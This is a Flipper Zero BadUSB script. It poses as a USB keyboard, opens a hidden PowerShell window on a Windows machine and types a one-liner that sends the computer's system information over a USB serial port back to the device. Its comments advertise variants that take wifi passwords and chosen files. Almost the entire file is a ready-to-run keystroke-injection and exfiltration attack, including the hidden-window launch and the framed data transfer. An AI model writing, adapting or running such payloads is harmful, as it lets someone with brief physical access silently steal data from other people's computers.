// [Bubbsy] Serial Bridge Exfil Automation (Updated for Momentum API 87.1)
// Injects a compact PowerShell stager that pipes system info, wifi passwords,
// or target files straight into the [Bubbsy] Serial Exfil & Bridge FAP via USB VCP.
let eventLoop = require("event_loop");
let gui = require("gui");
let dialogView = require("gui/dialog");
let badusb = require("badusb");
let notify = require("notification");

badusb.setup({ vid: 0x0483, pid: 0x5740, mfrName: "Flipper Devices", prodName: "Flipper Serial Bridge" });

let views = {
    dialog: dialogView.makeWith({
        header: "Bubbsy Serial Exfil",
        text: "Launch FAP on Flipper\nthen press Start",
        center: "Start"
    })
};

eventLoop.subscribe(views.dialog.input, function (_sub, button, eventLoop, badusb, notify) {
    if (button !== "center") return;
    if (badusb.isConnected()) {
        notify.blink("green", "short");
        badusb.press("GUI", "r");
        delay(500);
        badusb.println("powershell -WindowStyle Hidden -NoProfile");
        delay(800);

        // PowerShell one-liner that detects Flipper VCP COM port and sends framed system info
        let payload = '$p=Get-CimInstance Win32_SerialPort|?{$_.PNPDeviceID -match "VID_0483&PID_5740"};' +
            'if($p){$port=New-Object System.IO.Ports.SerialPort($p.DeviceID,115200,"None",8,"One");' +
            '$port.Open();' +
            '$data=[System.Text.Encoding]::UTF8.GetBytes((Get-ComputerInfo|Out-String));' +
            '$hdr=[System.Text.Encoding]::UTF8.GetBytes(">>>BUBBSY_FILE:sysinfo_${env:computername}.txt:"+$data.Length+"<<<\n");' +
            '$ftr=[System.Text.Encoding]::UTF8.GetBytes("\n>>>BUBBSY_EOF<<<\n");' +
            '$port.Write($hdr,0,$hdr.Length);' +
            '$port.Write($data,0,$data.Length);' +
            '$port.Write($ftr,0,$ftr.Length);' +
            '$port.Close()}';

        badusb.println(payload);
        badusb.quit();
        notify.success();
    } else {
        notify.error();
    }
    eventLoop.stop();
}, eventLoop, badusb, notify);

eventLoop.subscribe(gui.viewDispatcher.navigation, function (_sub, _, eventLoop, badusb) {
    badusb.quit();
    eventLoop.stop();
}, eventLoop, badusb);

gui.viewDispatcher.switchTo(views.dialog);
eventLoop.run();
